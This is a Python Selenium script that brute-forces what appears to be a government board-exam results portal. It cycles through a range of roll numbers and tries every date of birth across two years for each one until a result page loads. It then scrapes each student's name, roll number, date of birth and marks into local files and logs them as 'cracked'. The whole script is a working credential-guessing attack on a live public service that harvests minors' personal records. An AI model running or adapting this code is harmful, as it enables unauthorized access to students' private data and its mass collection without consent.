from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from datetime import datetime, timedelta
import time

driver = webdriver.Chrome()
driver.get("https://results.digilocker.gov.in/cbse202510thzaqplmkixcseoivft.html")
wait = WebDriverWait(driver, 0.1)

def LoadResults():
	try:
		wait.until(EC.visibility_of_element_located((By.XPATH, '//*[@id="10_CNAME"]')))

		name = driver.find_element(By.XPATH, '//*[@id="10_CNAME"]').text
		rollnumber = driver.find_element(By.XPATH, '//*[@id="10_RROLL"]').text
		dob = driver.find_element(By.XPATH, '//*[@id="10_DOB"]').text

		sub1 = driver.find_element(By.XPATH, '//*[@id="SUB1NM"]').text
		mark11 = int(driver.find_element(By.XPATH, '//*[@id="10_MRK11"]').text)
		mark12 = int(driver.find_element(By.XPATH, '//*[@id="10_MRK12"]').text)

		sub2 = driver.find_element(By.XPATH, '//*[@id="SUB2NM"]').text
		mark21 = int(driver.find_element(By.XPATH, '//*[@id="10_MRK21"]').text)
		mark22 = int(driver.find_element(By.XPATH, '//*[@id="10_MRK22"]').text)

		sub3 = driver.find_element(By.XPATH, '//*[@id="SUB3NM"]').text
		mark31 = int(driver.find_element(By.XPATH, '//*[@id="10_MRK31"]').text)
		mark32 = int(driver.find_element(By.XPATH, '//*[@id="10_MRK32"]').text)

		sub4 = driver.find_element(By.XPATH, '//*[@id="SUB4NM"]').text
		mark41 = int(driver.find_element(By.XPATH, '//*[@id="10_MRK41"]').text)
		mark42 = int(driver.find_element(By.XPATH, '//*[@id="10_MRK42"]').text)

		sub5 = driver.find_element(By.XPATH, '//*[@id="SUB5NM"]').text
		mark51 = int(driver.find_element(By.XPATH, '//*[@id="10_MRK51"]').text)
		mark52 = int(driver.find_element(By.XPATH, '//*[@id="10_MRK52"]').text)

		sub6 = driver.find_element(By.XPATH, '//*[@id="SUB6NM"]').text
		mark61 = int(driver.find_element(By.XPATH, '//*[@id="10_MRK61"]').text)
		mark62 = int(driver.find_element(By.XPATH, '//*[@id="10_MRK62"]').text)

		with open(f"Results/Result of {name}.txt", "w") as file:
			file.write(f"Name: {name}\n")
			file.write(f"Roll No: {rollnumber}\n")
			file.write(f"Date of Birth: {dob}\n\n")
			file.write(f"{sub1}: {mark11 + mark12}/100\n")
			file.write(f"{sub2}: {mark21 + mark22}/100\n")
			file.write(f"{sub3}: {mark31 + mark32}/100\n")
			file.write(f"{sub4}: {mark41 + mark42}/100\n")
			file.write(f"{sub5}: {mark51 + mark52}/100\n")
			file.write(f"{sub6}: {mark61 + mark62}/100\n")

		print(f"Cracked result of {name}")
		return True
	except: pass

def main():
	roll_num = driver.find_element(By.XPATH, '//*[@id="rroll"]')
	date = driver.find_element(By.XPATH, '//*[@id="dob_input"]')

	start_date = datetime.strptime("01-01-2009", "%d-%m-%Y")
	end_date = datetime.strptime("31-12-2010", "%d-%m-%Y")

	for num in range(14133627, 14133654):
		today = start_date
		submit = driver.find_element(By.XPATH, '//*[@id="submit"]')
		driver.execute_script("arguments[0].scrollIntoView(true);", submit)
		time.sleep(0.1)

		while today <= end_date:
			try:
				roll_num.clear()
				roll_num.send_keys(str(num))
				date.clear()
				date.send_keys(today.strftime("%d%m%Y"))
				submit.click()
				
				if LoadResults():
					driver.get("https://results.digilocker.gov.in/cbse202510thzaqplmkixcseoivft.html")

					roll_num = wait.until(EC.presence_of_element_located((By.XPATH, '//*[@id="rroll"]')))
					date = wait.until(EC.presence_of_element_located((By.XPATH, '//*[@id="dob_input"]')))
					roll_num.clear()
					roll_num.send_keys(str(num + 1))
					break
				else:
					today += timedelta(days=1)
			except:
				roll_num = wait.until(EC.presence_of_element_located((By.XPATH, '//*[@id="rroll"]')))
				date = wait.until(EC.presence_of_element_located((By.XPATH, '//*[@id="dob_input"]')))
				driver.execute_script("document.getElementById('rroll').value='';document.getElementById('dob_input').value='';")

	driver.quit()

if __name__ == "__main__":
	main()